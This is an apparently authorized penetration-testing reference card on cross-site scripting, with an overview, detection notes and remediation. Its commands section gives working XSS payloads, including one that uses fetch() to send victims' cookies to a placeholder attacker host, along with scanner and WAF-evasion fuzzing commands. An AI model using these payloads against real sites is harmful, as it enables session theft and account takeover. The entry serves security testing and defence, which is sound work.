---
id: WEB-XSS
title: "Cross-Site Scripting (Reflected & Stored)"
category: web-application
attack: ["T1059.007"]
platforms: ["web"]
tags: ["xss", "javascript", "dalfox", "csp"]
tools: ["dalfox", "xsstrike", "burpsuite"]
risk: medium
---
# Cross-Site Scripting (Reflected & Stored)

> **ATT&CK:** T1059.007 · **Category:** Web Application (VAPT) · **Platforms:** web · **OPSEC risk:** medium

## Overview

XSS lets an attacker inject JavaScript that executes in a victim's browser in the context of the vulnerable origin, enabling session theft, UI redressing, keylogging, and admin-action forgery. Reflected XSS echoes input straight back in a response (delivered via a crafted link); stored XSS persists the payload (comments, profiles, support tickets) and fires whenever any user - often a privileged admin - views it. DOM XSS executes entirely client-side via unsafe sinks.

## Commands

```bash
# Scan a single parameter with payload mutation and reflection/DOM analysis.
dalfox url "https://<TARGET>/search?q=FUZZ"
# Mass-scan a URL list (e.g. from waybackurls/gau) for reflected points.
cat urls.txt | dalfox pipe
# Baseline reflected probe; alert(document.domain) proves origin context.
"><script>alert(document.domain)</script>
# Event-handler payload for injection inside an HTML attribute value.
" onmouseover=alert(1) x="
# Authorized PoC: exfiltrate non-HttpOnly cookies to a collaborator host.
<img src=x onerror=fetch('https://<LHOST>/c?'+document.cookie)>
# Context-aware fuzzing and WAF-evasion payload generation.
python3 xsstrike.py -u "https://<TARGET>/search?q=test" --fuzzer
```

## Detection & OPSEC

Reflected XSS leaves little server-side trace beyond a single request in access logs - the exploit runs in the victim browser. Stored XSS writes the payload to the database/content store and may trigger alerts when it executes in an admin session. WAFs and RASP flag <script>, onerror=, javascript:, and event-handler patterns; CSP violation reports (report-uri/report-to) surface blocked inline scripts and unexpected script sources. Cookie/data exfiltration generates outbound requests to the attacker's host that appear in egress proxy, DNS, and NetFlow logs. Automated scanners (dalfox/XSStrike) produce bursts of mutated-parameter requests that stand out in WAF telemetry.

## Remediation

Apply context-aware output encoding (HTML, attribute, JS, URL) at every sink, preferring a framework's auto-escaping (React/Angular/templating) and avoiding innerHTML/document.write and other dangerous sinks. Deploy a strict Content-Security-Policy (nonce/hash-based, no unsafe-inline) and Trusted Types to neutralize injection. Set HttpOnly and Secure on session cookies so script cannot read them, and SameSite to limit CSRF chaining. Validate/allowlist input server-side as defense-in-depth, and monitor CSP reports for injection attempts.

## References

- https://owasp.org/www-community/attacks/xss/
- https://portswigger.net/web-security/cross-site-scripting
- https://github.com/hahwul/dalfox

